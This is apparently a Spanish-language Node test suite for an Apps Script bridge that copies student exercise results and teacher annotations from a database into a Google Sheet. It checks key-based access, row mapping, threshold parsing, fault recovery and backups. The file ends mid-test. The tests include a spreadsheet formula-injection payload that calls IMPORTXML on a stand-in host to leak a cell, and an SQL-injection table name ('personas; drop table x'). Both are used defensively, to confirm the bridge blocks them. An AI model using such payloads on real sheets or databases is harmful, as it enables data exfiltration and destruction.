// El guion del puente de verdad (puente.gs), con los servicios de Google imitados y la base de datos de la copia local.
//   base-de-datos/pruebas/levantar.sh puente/pruebas/puente.test.mjs     (desde la raíz)
import test from "node:test";
import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import { execFileSync } from "node:child_process";
import { google, Hoja } from "./google-de-mentira.mjs";

const { ENTRADA, DATOS, CLAVE, PG } = process.env;
async function pedir(url, cabeceras, cuerpo) {
  const r = await fetch(url, { method: cuerpo === undefined ? "GET" : "POST", body: cuerpo && JSON.stringify(cuerpo), headers: { "content-type": "application/json", ...cabeceras } });
  const t = await r.text();
  return { bien: r.ok, datos: t ? JSON.parse(t) : null };
}
const bien = async (p) => { const r = await p; assert.ok(r.bien, JSON.stringify(r)); return r.datos; };
const rechazado = async (p, motivo) => { const r = await p; assert.ok(!r.bien, `ha pasado: ${JSON.stringify(r)}`); if (motivo) assert.equal(r.datos.details, motivo, JSON.stringify(r)); };
const dentro = (sql) => execFileSync("docker", ["exec", "-i", "-e", `PGPASSWORD=${PG}`, "registro-bd", "psql", "-h", "localhost", "-U", "postgres", "-d", "postgres", "-v", "ON_ERROR_STOP=1", "-qAt"], { input: sql, maxBuffer: 1 << 28 }).toString().trim();
const entrar = async (alias) => (await bien(pedir(`${ENTRADA}/token?grant_type=password`, {}, { email: `${alias}@example.com`, password: CLAVE }))).access_token;
const comoAlumno = (ficha, f, cuerpo) => pedir(`${DATOS}/rpc/${f}`, { authorization: `Bearer ${ficha}` }, cuerpo);
const conLlave = (llave, f, cuerpo = {}) => pedir(`${DATOS}/rpc/${f}`, llave ? { "x-llave": llave } : {}, cuerpo);
const crearLlave = (para, alias) => dentro(`select privado.crear_llave('${para}', codigo) from privado.personas where correo = '${alias}@example.com'`);

const LLAVE = crearLlave("puente", "profesora"), LECTURA = crearLlave("lectura", "profesora"), OTRA = crearLlave("puente", "profesor2");
const F = { ana: await entrar("ana"), blas: await entrar("blas"), dario: await entrar("dario"), profesora: await entrar("profesora") };

const CABECERA = ["Timestamp", "Email Address", "Nombre y apellidos", "Práctica", "Fecha y hora", "Nota sobre 10 (primer intento)", "Nota sobre 10 (tras corregir)", "Ejercicios hechos",
  "Ejercicios de la ficha", "¿Ficha completa?", "Notas del bajo en total", "Aciertos al primer intento", "Aciertos tras corregir", "Reintentos", "Tiempo de trabajo (segundos)",
  "Acordes: fallos por apariciones", "Código de la práctica", "Contenidos del curso: fallos por apariciones", "Modo", "Origen", "Pasada", "Solución vista"];
const PONDERACION = [["Asignatura", "Bloque", "Puntos", "Fuente", "Listón", "Excluido", "Listón por tema"], ["A3", "Análisis armónico", 0.5, "app:Análisis", 6, "", "A-7 a A-9: 9"]];
const nuevo = ({ cabecera = CABECERA, ponderacion = PONDERACION, ...mas } = {}) => google({ datos: DATOS, propiedades: { LLAVE, HOJA: "la-hoja" },
  hojas: [new Hoja("Form Responses 1", [cabecera]), new Hoja("Ponderación", ponderacion)], ...mas });
const filas = (g) => g.hojas[0].filas.slice(1).map((f) => Object.fromEntries(g.hojas[0].filas[0].map((r, i) => [r, f[i] ?? ""])));

async function hacer(ficha, { tipo = "ficha", repartida = true, modo = "Análisis", titulo = "Tema 7 · V7 en inversión", leccion = "A-7", nota = "8,5", termina = true, solucion = false, hora = "2026-12-10T18:05:00Z", valores = {} } = {}) {
  const id = randomUUID(), f = (que, c) => bien(comoAlumno(ficha, que, c));
  await f("abrir_pasada", { p_id: id, p_aplicacion: "armonizar", p_version_aplicacion: "p", p_tipo: tipo, p_repartida: repartida, p_modo: modo, p_titulo: titulo, p_lecciones: [leccion], p_filtro: null, p_fragmentos: ["x-1", "x-2"], p_empezada_en: "2026-12-10T17:50:00Z" });
  for (const k of [1, 2]) await f("guardar_registro", { p_id: randomUUID(), p_pasada_id: id, p_version_aplicacion: "p", p_tipo: "foto", p_segundos: k * 50, p_ocurrido_en: hora, p_formato: 1, p_datos: { notas: [{ bien: true, cifra: "6" }] }, p_ejercicio: k, p_intento: 1, p_fragmento: `x-${k}`, p_aciertos: 1, p_total: 1 });
  if (solucion) for (const k of [2, 2]) await f("guardar_registro", { p_id: randomUUID(), p_pasada_id: id, p_version_aplicacion: "p", p_tipo: "solucion", p_segundos: 100, p_ocurrido_en: hora, p_formato: 1, p_datos: {}, p_ejercicio: k });
  if (termina) await f("terminar_pasada", { p_id: id, p_terminada_en: hora, p_formato: 1, p_valores: { ALUMNO: "", PRACTICA: titulo, MODO: modo, FECHA: "2026-12-10 18:50", NOTA: nota, NOTAFIN: "10", HECHOS: 2, PREVISTOS: 2, COMPLETA: "sí",
    TOTAL: 20, ACPRI: 17, ACFIN: 20, REINT: 3, SEGUNDOS: 640, CONTENIDOS: "+6=1/4 | V=2/16", CURSO: "V7 en inversión=3/20", CODIGO: `;${titulo};2026-12-10 18:50;2;2;si;8,5;10;20;17;85;20;100;3;640`, ...valores } });
  return id;
}

test("sin llave, con una mala, o con sesión de alumno o de profesor, no se llama a nada del puente", async () => {
  const ORDENES = [["puente_pendientes"], ["puente_marcar", { p_ids: [] }], ["puente_anotar", { p_listones: [], p_avisos: [] }], ["leer_tabla", { p_tabla: "personas" }], ["leer_tabla", { p_tabla: "registros" }],
    ["puente_entradas_nuevas"], ["puente_entradas_avisadas", { p_correos: [] }], ["puente_anotaciones"], ["puente_anotaciones_hechas", { p_pasadas: [], p_quitadas: [] }], ["leer_tabla", { p_tabla: "anotaciones" }]];
  for (const [f, c] of ORDENES) {
    for (const mala of [undefined, "", "puente_00", `${LLAVE}0`]) await rechazado(conLlave(mala, f, c), "llave_mal");
    for (const quien of ["ana", "profesora"]) await rechazado(comoAlumno(F[quien], f, c ?? {}));
  }
  for (const [f, c] of ORDENES) if (c?.p_tabla !== "registros") await rechazado(conLlave(LECTURA, f, c), "llave_mal");
  for (const t of ["llaves", "entradas_rechazadas", "puente", "auth.users", "personas; drop table x"]) await rechazado(conLlave(LLAVE, "leer_tabla", { p_tabla: t }), "tabla_desconocida");
  for (const t of ["pasadas", "listones", "personas"]) for (const [verbo, cuerpo] of [["GET"], ["DELETE"], ["PATCH", "{}"]])
    assert.ok(!(await fetch(`${DATOS}/${t}?codigo=neq.x`, { method: verbo, body: cuerpo, headers: { "x-llave": LLAVE, "content-type": "application/json" } })).ok, `${verbo} ${t}`);
});

test("la llave de lectura ve la actividad y ninguna tabla con nombres", async () => {
  for (const t of ["grupos", "matriculas", "pasadas", "registros", "errores", "listones"]) assert.doesNotMatch(JSON.stringify(await bien(conLlave(LECTURA, "leer_tabla", { p_tabla: t }))), /@|Inventad/);
  for (const t of ["personas", "centros", "codigos", "profesores", "pasadas_en_la_hoja"]) await rechazado(conLlave(LECTURA, "leer_tabla", { p_tabla: t }), "llave_mal");
});

test("de la llave solo se guarda la huella, y crear otra anula la anterior", async () => {
  assert.ok(!dentro("select string_agg(l::text, ' ') from privado.llaves l").includes(LLAVE.slice(7)));
  const vieja = crearLlave("lectura", "profesor2"), nueva = crearLlave("lectura", "profesor2");
  await rechazado(conLlave(vieja, "leer_tabla", { p_tabla: "grupos" }), "llave_mal");
  await bien(conLlave(nueva, "leer_tabla", { p_tabla: "grupos" }));
});

test("la fila sale igual que la del formulario, con las columnas en cualquier orden", async () => {
  const id = await hacer(F.ana, { solucion: true });
  const g = nuevo({ cabecera: [...CABECERA].reverse().concat("Otra columna de Diego") });
  g.llamar("pasar");
  assert.deepEqual(filas(g), [{ "Timestamp": new Date("2026-12-10T18:05:00Z"), "Email Address": "ana@example.com", "Nombre y apellidos": "Ana Inventada", "Práctica": "Tema 7 · V7 en inversión", "Fecha y hora": "2026-12-10 18:50",
    "Nota sobre 10 (primer intento)": 8.5, "Nota sobre 10 (tras corregir)": 10, "Ejercicios hechos": 2, "Ejercicios de la ficha": 2, "¿Ficha completa?": "sí", "Notas del bajo en total": 20, "Aciertos al primer intento": 17,
    "Aciertos tras corregir": 20, "Reintentos": 3, "Tiempo de trabajo (segundos)": 640, "Acordes: fallos por apariciones": "+6=1/4 | V=2/16",
    "Código de la práctica": ";Tema 7 · V7 en inversión;2026-12-10 18:50;2;2;si;8,5;10;20;17;85;20;100;3;640", "Contenidos del curso: fallos por apariciones": "V7 en inversión=3/20", "Modo": "Análisis",
    "Origen": "plataforma", "Pasada": id, "Solución vista": 1, "Otra columna de Diego": "" }]);
  g.llamar("pasar");
  assert.equal(filas(g).length, 1);
});

test("pasa lo terminado, llegue o no al mínimo; ni sueltos, ni práctica libre, ni lo de otro profesor", async () => {
  const si = [await hacer(F.ana, { nota: "3" }), await hacer(F.ana, { nota: "9" }), await hacer(F.profesora, { hora: "2026-12-11T10:00:00Z" })];
  await hacer(F.ana, { tipo: "ejercicio" }); await hacer(F.ana, { repartida: false }); await hacer(F.ana, { termina: false });
  const deOtro = await hacer(F.dario);
  const g = nuevo();
  g.llamar("pasar");
  assert.deepEqual(filas(g).map((f) => f.Pasada).sort(), [...si].sort());
  const h = nuevo({ propiedades: { LLAVE: OTRA, HOJA: "la-hoja" } });
  h.llamar("pasar");
  assert.deepEqual(filas(h).map((f) => f.Pasada), [deOtro]);
  assert.equal(await bien(conLlave(OTRA, "puente_marcar", { p_ids: [await hacer(F.ana)] })), 0);
  nuevo().llamar("pasar");
});

test("el título de Contrapunto llega empezando por su código; los demás, tal cual", async () => {
  await hacer(F.ana, { modo: "Contrapunto", leccion: "Co-1", titulo: "Retardos", hora: "2026-12-10T18:01:00Z" });
  await hacer(F.ana, { modo: "Contrapunto", leccion: "Co-1", titulo: "Co-1 · Retardos", hora: "2026-12-10T18:02:00Z" });
  await hacer(F.ana, { modo: "Contrapunto", leccion: "Co-1", titulo: "Co-10 y otros", hora: "2026-12-10T18:03:00Z" });
  await hacer(F.ana, { titulo: "Repaso", hora: "2026-12-10T18:04:00Z" });
  await hacer(F.ana, { modo: "Contrapunto", leccion: "Co-2", titulo: "Co-2 · Contrapunto · Retardos", hora: "2026-12-10T18:05:00Z" });
  await hacer(F.ana, { leccion: "A-10", titulo: "A-10 · Análisis", hora: "2026-12-10T18:06:00Z" });
  const g = nuevo();
  g.llamar("pasar");
  assert.deepEqual(filas(g).map((f) => f["Práctica"]), ["Co-1 · Retardos", "Co-1 · Retardos", "Co-1 · Co-10 y otros", "Repaso", "Co-2 · Contrapunto · Retardos", "A-10 · Análisis"]);
});

test("un texto que parece una fórmula se queda en texto", async () => {
  const malo = '=IMPORTXML("https://malo.example/?"&B2;"//a")';
  await hacer(F.ana, { titulo: malo, valores: { CONTENIDOS: "=1+1", CURSO: "'x" } });
  const g = nuevo();
  g.llamar("pasar");
  assert.deepEqual(filas(g).map((f) => [f["Práctica"], f["Acordes: fallos por apariciones"], f["Contenidos del curso: fallos por apariciones"]]), [[malo, "=1+1", "'x"]]);
});

test("si se corta en cualquier punto, no se pierde ni se repite ninguna", async () => {
  const cortes = [["puente_pendientes", "antes"], ["puente_pendientes", "después"], ["puente_marcar", "antes"], ["puente_marcar", "después"], ["puente_anotar", "antes"]];
  for (const [orden, cuando] of cortes) {
    const ids = [await hacer(F.ana), await hacer(F.blas)], g = nuevo();
    g.averia = (o) => (o === orden ? cuando : null);
    assert.throws(() => g.llamar("pasar"), /no ha contestado bien/);
    assert.equal(g.peticiones.filter((x) => x === orden).length, 3);      // lo reintenta antes de rendirse
    g.averia = () => null;
    g.llamar("pasar"); g.llamar("pasar");
    assert.deepEqual(filas(g).map((f) => f.Pasada).sort(), [...ids].sort(), `${orden} ${cuando}`);
  }
  const ids = [await hacer(F.ana), await hacer(F.ana), await hacer(F.ana)], g = nuevo();
  let n = 0;
  g.hojas[0].averia = () => { if (++n === 2) throw new Error("la hoja no responde"); };
  g.llamar("pasar");
  assert.equal(filas(g).length, 2);
  assert.match(g.propiedades.AVISOS, /Una ficha no se ha podido escribir/);
  g.llamar("pasar");
  assert.deepEqual(filas(g).map((f) => f.Pasada).sort(), [...ids].sort());
  assert.equal(g.propiedades.AVISOS, undefined);
});

test("una fila que Diego borra de la hoja no vuelve; con otra pasada en marcha, no se hace nada", async () => {
  await hacer(F.ana);
  const g = nuevo();
  g.ocupado = true; g.llamar("pasar");
  assert.equal(g.peticiones.length, 0);
  g.ocupado = false; g.llamar("pasar");
  assert.equal(filas(g).length, 1);
  g.hojas[0].filas.pop();
  g.llamar("pasar");
  assert.equal(filas(g).length, 0);
});

test("muchas fichas pasan por tandas, en orden", async () => {
  for (let i = 0; i < 7; i++) await hacer(F.ana, { hora: `2026-12-10T18:0${i}:00Z` });
  const g = nuevo();
  assert.equal(g.llamar("unaPasada_", { tanda: 3 }).escritas, 7);
  assert.equal(g.peticiones.filter((x) => x === "puente_pendientes").length, 3);
  assert.deepEqual(filas(g).map((f) => f.Timestamp.getUTCMinutes()), [0, 1, 2, 3, 4, 5, 6]);
});

test("con una columna que falta o repetida no se escribe nada, y se avisa; al arreglarla, pasan", async () => {
  const id = await hacer(F.ana);
  for (const cabecera of [CABECERA.filter((c) => c !== "Pasada"), [...CABECERA, "Modo"]]) {
    const g = nuevo({ cabecera });
    g.llamar("pasar");
    assert.equal(filas(g).length, 0);
    assert.match((await bien(pedir(`${DATOS}/puente`, { authorization: `Bearer ${F.profesora}` })))[0].avisos.join(), /«Pasada»|dos columnas «Modo»/);
  }
  const g = nuevo();
  g.llamar("pasar");
  assert.deepEqual(filas(g).map((f) => f.Pasada), [id]);
});

test("un reloj adelantado no escribe fechas del futuro", async () => {
  await hacer(F.ana, { hora: "2031-01-01T00:00:00Z" });
  const g = nuevo();
  g.llamar("pasar");
  assert.ok(Math.abs(filas(g)[0].Timestamp - Date.now()) < 60000);
});

// ---------- Listones ----------
const pond = (...filas) => { const r = nuevo().llamar("leerPonderacion", [PONDERACION[0], ...filas]); return { ...r, corto: r.listones?.map((l) => `${l.asignatura} ${l.modo} ${l.leccion ?? "*"} ${l.minimo}`) }; };
const uno = (tramos, liston = 6) => pond(["A3", "Análisis armónico", 1, "app:Análisis", liston, "", tramos]);

test("listones: el general, los temas y los tramos", () => {
  assert.deepEqual([...uno("").corto], ["A3 Análisis * 6"]);
  assert.deepEqual([...uno("A-7 a A-9: 9").corto], ["A3 Análisis * 6", "A3 Análisis A-7 9", "A3 Análisis A-8 9", "A3 Análisis A-9 9"]);
  assert.equal(uno("A-7 a A-20: 9").listones.length, 15);
  assert.deepEqual([...uno("A-7 a A-8: 9,5 · A-5: 6", "8,5").corto], ["A3 Análisis * 8.5", "A3 Análisis A-7 9.5", "A3 Análisis A-8 9.5", "A3 Análisis A-5 6"]);
  assert.deepEqual([...uno("Co-1 a Co-2: 7", "").corto], ["A3 Análisis Co-1 7", "A3 Análisis Co-2 7"]);
  for (const nada of ["", 0, "0"]) { assert.equal(uno("", nada).listones.length, 0); assert.equal(uno("", nada).avisos.length, 0); }
});

test("listones: lo mal escrito avisa y vale el general", () => {
  for (const mal of ["A-20 a A-7: 9", "A-7", "A-7: nueve", "A-7: 11", "A-7 a Co-9: 9", "tema 7: 9", "A-0: 9"]) {
    const r = uno(mal);
    assert.deepEqual([...r.corto], ["A3 Análisis * 6"], mal);
    assert.equal(r.avisos.length, 1, mal);
  }
  const doble = uno("A-7 a A-8: 9 · A-8: 7");
  assert.deepEqual([...doble.corto], ["A3 Análisis * 6", "A3 Análisis A-7 9"]);
  assert.match(doble.avisos[0], /A-8 con dos listones/);
  assert.match(uno("", "seis").avisos[0], /no entiendo el listón «seis»/);
});

// Los casos que comparten los dos guiones de la hoja (casos-liston-por-tema.json), con el prefijo obligatorio.
// Celda, temas que se entienden, trozos malos y temas repetidos.
const FECHA = "una celda que la hoja ha convertido en fecha u hora", TRES = { "A-1": 6, "A-2": 6, "A-3": 6 };
const entera = (celda) => [celda, {}, [String(celda)]];
const CASOS = [
  ["", {}], [" ", {}], ["A-5: 6", { "A-5": 6 }], entera("5: 6"), ["a-5:6", { "A-5": 6 }], ["A-5: 6,5", { "A-5": 6.5 }], ["A-5: 6.5", { "A-5": 6.5 }],
  ["A-5: 6 · A-6: 6", { "A-5": 6, "A-6": 6 }], ["A-5: 6; A-6: 7", { "A-5": 6, "A-6": 7 }], ["A-5: 6 ·", { "A-5": 6 }],
  ["A-1 a A-3: 6", TRES], entera("1 a 3: 6"), ["A-1 - A-3: 6", TRES], ["A-1-A-3: 6", TRES], entera("1–3: 6"), entera("1..3: 6"),
  ["A-1 a A-3: 6 · A-9: 8", { ...TRES, "A-9": 8 }], ["A-4 a A-4: 6", { "A-4": 6 }], ["A-5: 0", { "A-5": 0 }], ["A-5: 10", { "A-5": 10 }], ["A-5: 6 · A-5: 6", { "A-5": 6 }],
  ["A-5: 6 · A-5: 7", {}, [], ["A-5"]], ["A-1 a A-3: 6 · A-2: 8", { "A-1": 6, "A-3": 6 }, [], ["A-2"]],
  ["A-1 a A-4: 6 · A-3 a A-6: 8", { "A-1": 6, "A-2": 6, "A-5": 8, "A-6": 8 }, [], ["A-3", "A-4"]],
  ...["A-5: 6, A-6: 6", "A-5, A-6: 6", "A-6 a A-5: 6", "A-5: 11", "A-5: -1", "A-0: 6", "A-5 6", "A-5:", "A3-5: 6", "Tema 5: 6", "6"].map(entera),
  ["A-5: 6 · cinco: 7 · A-9: 8", { "A-5": 6, "A-9": 8 }, ["cinco: 7"]], entera(6), [new Date("1899-12-30T05:06:00"), {}, [FECHA]],
  entera("A-7 a 20: 9"), entera("7 a A-20: 9"), ["A-1..A-3: 6", TRES],
  // Contrapunto
  ["Co-1: 6", { "Co-1": 6 }], ["Co-1: 6 · Co-2: 7,5", { "Co-1": 6, "Co-2": 7.5 }], ["Co-1 a Co-3: 6", { "Co-1": 6, "Co-2": 6, "Co-3": 6 }], ["co-1: 6", { "Co-1": 6 }],
  ["A-9: 6 · Co-9: 8", { "A-9": 6, "Co-9": 8 }], ...["Co-1 a 3: 6", "A-5 a Co-2: 6", "Co-3 a Co-1: 6", "Co 1: 6"].map(entera), ["Co-1: 6 · Co-1: 8", {}, [], ["Co-1"]],
  // Y los que no están en esa lista
  ["A-5: 6\nA-6: 7\r\nA-7: 8\rA-8: 9", { "A-5": 6, "A-6": 7, "A-7": 8, "A-8": 9 }], ["A-1–A-3: 6", TRES], ["A-10: 9 · A-1: 6", { "A-10": 9, "A-1": 6 }],
  ["A-5: 0 · A-5: 6", {}, [], ["A-5"]], ...["7: 9", "7 a 20: 9", "A-5: 6 / A-6: 7", "A-5:6|A-6:7", "X-5: 6"].map(entera),
];
test("listones: los casos comunes con los dos guiones de la hoja", () => {
  const g = nuevo();
  for (const [celda, temas, malos = [], dobles = []] of CASOS) {
    const r = g.llamar("leerTramos", celda);
    assert.deepEqual({ temas: Object.fromEntries(r.temas), malos: [...r.malos], dobles: [...r.dobles] }, { temas, malos, dobles }, String(celda));
  }
});

test("listones: un tema con 0 no tiene mínimo, aunque haya uno general", async () => {
  nuevo({ ponderacion: [PONDERACION[0], ["A3", "Análisis", 1, "app:Análisis", 6, "", "A-5: 0 · A-10: 9"]] }).llamar("pasar");
  const liston = (tema) => bien(comoAlumno(F.ana, "mi_liston", { p_aplicacion: "armonizar", p_modo: "Análisis", p_leccion: tema }));
  assert.deepEqual([await liston("A-5"), await liston("A-1"), await liston("A-10"), await liston(null)], [null, 6, 9, 6]);
});

test("al cerrar la evaluación, la columna que pasa de «Concepto» a «Tarea» no afecta al puente", async () => {
  await hacer(F.ana, { modo: "Contrapunto", leccion: "Co-2", titulo: "Co-2 · Contrapunto · Retardos" });
  const g = nuevo({ ponderacion: [["Previstas", ...PONDERACION[0]], ["", "A3", "Contrapunto", 1, "app:Contrapunto", 6, "", "Co-2: 7"]] });
  const otras = ["Concepto", "Tarea"].map((rotulo) => new Hoja(`Notas a mano (${rotulo})`, [["Asignatura", rotulo, "Nota"], ["A3", "Dictado", 7]]));
  const foto = new Hoja("Ponderación Ev1", [PONDERACION[0], ["A3", "Contrapunto", 1, "app:Contrapunto", 2, "", ""]]);
  g.hojas.push(foto, ...otras);
  const antes = JSON.stringify([foto, ...otras].map((h) => h.filas));
  g.llamar("pasar");
  assert.deepEqual(filas(g).map((f) => [f["Práctica"], f.Modo]), [["Co-2 · Contrapunto · Retardos", "Contrapunto"]]);
  assert.equal(g.propiedades.AVISOS, undefined);
  assert.equal(JSON.stringify([foto, ...otras].map((h) => h.filas)), antes);
  const liston = (tema) => bien(comoAlumno(F.ana, "mi_liston", { p_aplicacion: "armonizar", p_modo: "Contrapunto", p_leccion: tema }));
  assert.deepEqual([await liston("Co-2"), await liston("Co-1")], [7, 6]);
});

test("listones: bloques, fuentes y exclusiones", () => {
  const f = (bloque, fuente, liston = 6, excluido = "", asignatura = "A3") => [asignatura, bloque, 1, fuente, liston, excluido, ""];
  assert.deepEqual([...pond(f("Práctica", "app:Contrapunto + manual:Ejercicios: varios + app:Audición", 8)).corto], ["A3 Contrapunto * 8", "A3 Audición * 8"]);
  for (const x of [true, "true", "si", "Sí", "x", "1", 1, "VERDADERO"]) assert.equal(pond(f("B", "app:Análisis", 6, x)).listones.length, 0, String(x));
  for (const x of [false, "", "no", "0"]) assert.equal(pond(f("B", "app:Análisis", 6, x)).listones.length, 1, String(x));
  const mal = pond(f("B", "app:Analisis"));
  assert.equal(mal.listones.length, 0); assert.match(mal.avisos[0], /no es ninguno de los cinco modos/);
  const dos = pond(f("B", "app:Análisis"), f("C", "app:Análisis", 9), f("D", "app:Análisis", 9, "", "A4"));
  assert.deepEqual([...dos.corto], ["A4 Análisis * 9"]); assert.match(dos.avisos[0], /está en 2 bloques \(B, C\)/);
  assert.equal(pond(f("B", "app:Análisis"), f("C", "app:Análisis", 9, "x")).listones[0].minimo, 6);
  assert.equal(pond(f("", "app:Análisis"), f("B", "app:Análisis", 6, "", " ")).listones, null);     // ninguna fila que valga: no se vacía la tabla
});

test("listones: la copia sustituye a la anterior, el alumno ve el suyo, y si la pestaña falla se conserva", async () => {
  const liston = (tema, modo = "Análisis") => bien(comoAlumno(F.ana, "mi_liston", { p_aplicacion: "armonizar", p_modo: modo, p_leccion: tema }));
  nuevo().llamar("pasar");
  assert.deepEqual([await liston("A-5"), await liston("A-7"), await liston("A-10")], [6, 9, 6]);
  nuevo({ ponderacion: [PONDERACION[0], ["A3", "Análisis", 1, "app:Análisis", 7, "", ""]] }).llamar("pasar");
  assert.deepEqual([await liston("A-5"), await liston("A-7")], [7, 7]);
  const estado = async () => (await bien(pedir(`${DATOS}/puente`, { authorization: `Bearer ${F.profesora}` })))[0], antes = await estado();
  for (const ponderacion of [[["Asignatura", "Bloque"]], [PONDERACION[0]]]) nuevo({ ponderacion }).llamar("pasar");
  const ahora = await estado();
  assert.equal(await liston("A-5"), 7);
  assert.equal(ahora.listones_copiados_en, antes.listones_copiados_en);
  assert.ok(ahora.ultima_vez > antes.ultima_vez);
  assert.equal(ahora.avisos.length, 1);
  for (const f of [F.ana, undefined]) assert.deepEqual((await pedir(`${DATOS}/puente`, f ? { authorization: `Bearer ${f}` } : {})).datos?.length ?? 0, 0);
});

// ---------- Lo anotado en clase ----------
const DE_CLASE = ["Sello", "Correo", "Alumno", "Grupo", "Asignatura", "Modo", "Procedencia", "Nota", "Escritura", "OK2", "Armonía", "Comentario", "id", "Evaluación", "Tema", "Sintaxis", "Lección"];
const VIEJA = [new Date("2026-11-10T10:00:00Z"), "ana@example.com", "Ana Inventada", "A3", "A3", "", "Escrito", 7, "", "", "", "a mano", "", "1.ª", "", "", ""];
const conAnotaciones = ({ cabecera = DE_CLASE, evaluacion = [["", ""], ["Evaluación que se calcula", "2.ª"]], ...mas } = {}) => {
  const g = nuevo(mas);
  g.hojas.push(new Hoja("Anotaciones", [cabecera, VIEJA]), new Hoja("Evaluación", evaluacion));
  g.anotadas = () => g.hojas[2].filas.slice(1).map((f) => Object.fromEntries(cabecera.map((r, i) => [r, f[i] ?? ""])));
  return g;
};
const GRUPO = Number(dentro("select g.id from public.matriculas m join public.grupos g on g.id = m.grupo_id join privado.personas p on p.codigo = g.profesor join privado.personas a on a.codigo = m.codigo where a.correo = 'ana@example.com' and m.activa and p.correo = 'profesora@example.com' limit 1"));
const ANA = dentro("select codigo from privado.personas where correo = 'ana@example.com'");
async function anotar(mas) {
  const p_id = randomUUID();
  await bien(comoAlumno(F.profesora, "anotar", { p_id, p_codigo: ANA, p_grupo_id: GRUPO, p_temas: ["A-7", "A-8", "A-12"], p_marcas: { "Cifrado barroco": 1, "Paralelas y directas": 2 }, p_leccion: "", p_anotada_en: "2026-12-20T11:30:00Z", ...mas }));
  return p_id;
}
const quitarla = (p_id) => bien(comoAlumno(F.profesora, "quitar_anotacion", { p_id }));

test("lo anotado en clase pasa como lo escribía la pantalla de la hoja, una sola vez, y sin tocar lo que había", async () => {
  const [grupo, asignatura] = dentro(`select nombre || '|' || asignatura from public.grupos where id = ${GRUPO}`).split("|");
  const uno = await anotar(), dos = await anotar({ p_temas: [], p_marcas: { Modulación: 3 }, p_leccion: "medias", p_anotada_en: "2026-12-20T11:31:00Z" });
  const g = conAnotaciones();
  g.llamar("pasar");
  const comun = { Correo: "ana@example.com", Alumno: "Ana Inventada", Grupo: grupo, Asignatura: asignatura, Modo: "", Procedencia: "Escrito", OK2: "", "Armonía": "", Comentario: "", "Evaluación": "2.ª" };
  assert.deepEqual(g.anotadas().slice(1), [
    { ...comun, Sello: new Date("2026-12-20T11:30:00Z"), Nota: 7.5, Tema: "A-7, A-8, A-12", Escritura: "Paralelas y directas:2 · Cifrado barroco:1", Sintaxis: "", "Lección": "", id: uno },
    { ...comun, Sello: new Date("2026-12-20T11:31:00Z"), Nota: 6, Tema: "", Escritura: "", Sintaxis: "Modulación:3", "Lección": "Lo usa a medias", id: dos }]);
  assert.deepEqual(g.hojas[2].filas[1], VIEJA);
  assert.equal(filas(g).length, 0);
  g.llamar("pasar");
  assert.equal(g.anotadas().length, 3);
  assert.equal(g.propiedades.AVISOS, undefined);

  await quitarla(uno); g.llamar("pasar");                                 // deshecha después: sin nota, y la fila se queda
  assert.deepEqual(g.anotadas().map((f) => f.Nota), [7, "", 6]);
  g.hojas[2].filas[2][7] = 5; g.llamar("pasar");                          // si luego él escribe otra a mano, no se le vuelve a borrar
  assert.deepEqual(g.anotadas().map((f) => f.Nota), [7, 5, 6]);
  await quitarla(await anotar()); g.llamar("pasar");                      // deshecha antes de pasar: ni llega
  assert.equal(g.anotadas().length, 3);
});

test("lo anotado en clase: un corte por medio no repite ni deja una nota deshecha contando", async () => {
  const id = await anotar(), g = conAnotaciones();
  g.averia = (o) => (o === "puente_anotaciones_hechas" ? "antes" : null);
  g.llamar("pasar");
  assert.match(g.propiedades.AVISOS, /no ha podido pasar a la hoja; no se pierde/);
  assert.equal(g.anotadas().length, 2);
  g.averia = () => null; g.llamar("pasar");
  assert.equal(g.anotadas().length, 2);
  assert.equal(g.propiedades.AVISOS, undefined);

  const otra = await anotar();
  g.averia = (o) => (o === "puente_anotaciones_hechas" ? "antes" : null); g.llamar("pasar");
  await quitarla(otra); g.averia = () => null; g.llamar("pasar");
  assert.deepEqual(g.anotadas().map((f) => [f.id, f.Nota]), [["", 7], [id, 7.5], [otra, ""]]);
});

test("lo anotado en clase: si a la hoja le falta algo, avisa, no escribe, y las fichas pasan igual", async () => {
  await anotar();
  for (const [mal, dice] of [[{ cabecera: DE_CLASE.filter((x) => x !== "Lección") }, /falta la columna «Lección»/], [{ evaluacion: [["Otra cosa", "2.ª"]] }, /no encuentro cuál se calcula/]]) {
    const g = conAnotaciones(mal), ficha = await hacer(F.ana);
    g.llamar("pasar");
    assert.deepEqual(filas(g).map((f) => f.Pasada), [ficha]);
    assert.equal(g.anotadas().length, 1); assert.match(g.propiedades.AVISOS, dice);
  }
  const g = conAnotaciones({ cabecera: DE_CLASE.filter((x) => x !== "Evaluación") });       // esa columna puede no estar
  g.llamar("pasar");
  assert.equal(g.anotadas().length, 2);
});

// ---------- La noche y los avisos ----------
test("la copia de seguridad lo trae todo, y con ella se rehacen las tablas", () => {
  const g = nuevo();
  g.llamar("copia_");
  const [raiz] = g.carpetas, [copia] = raiz.dentro, partes = copia.archivos.flatMap((a) => a.partes ?? []);
  assert.match(copia.nombre, /^\d{4}-\d{2}-\d{2}$/);
  assert.equal(raiz.acceso, "PRIVADO");
  const cuenta = JSON.parse(copia.archivos.at(-1).contenido).filas;
  for (const [tabla, n] of Object.entries(cuenta)) {
    const esquema = ["grupos", "matriculas", "pasadas", "registros", "errores", "listones", "anotaciones"].includes(tabla) ? "public" : "privado";
    const filas = partes.filter((p) => p.nombre.startsWith(`${tabla}-0`)).flatMap((p) => JSON.parse(p.contenido));
    assert.equal(filas.length, n);
    const etiqueta = "$copia$", rehecha = `jsonb_populate_recordset(null::${esquema}.${tabla}, ${etiqueta}${JSON.stringify(filas)}${etiqueta})`;
    assert.equal(dentro(`select (select count(*) from (select * from ${esquema}.${tabla} except select * from ${rehecha}) a) || ' ' || (select count(*) from (select * from ${rehecha} except select * from ${esquema}.${tabla}) b)`), "0 0", tabla);
  }
  assert.ok(cuenta.personas > 0 && cuenta.registros > 0);
});

test("una tabla larga llega entera por trozos", async () => {
  const total = Number(dentro("select count(*) from public.registros")), ids = [];
  assert.ok(total > 10);
  for (let tras = null, vez = 0; vez === 0 || tras; vez++) {
    const r = await bien(conLlave(LLAVE, "leer_tabla", { p_tabla: "registros", p_tras: tras, p_limite: 5 }));
    ids.push(...r.filas.map((x) => x.id)); tras = r.sigue;
  }
  assert.equal(new Set(ids).size, total); assert.equal(ids.length, total);
});

test("se guardan 30 copias, una por día; una a medias no pasa por buena, y si falla llega un correo", () => {
  const g = nuevo();
  g.llamar("copia_");
  const [raiz] = g.carpetas;
  for (let i = 1; i <= 35; i++) raiz.createFolder(`2025-01-${String(i).padStart(2, "0")}`);
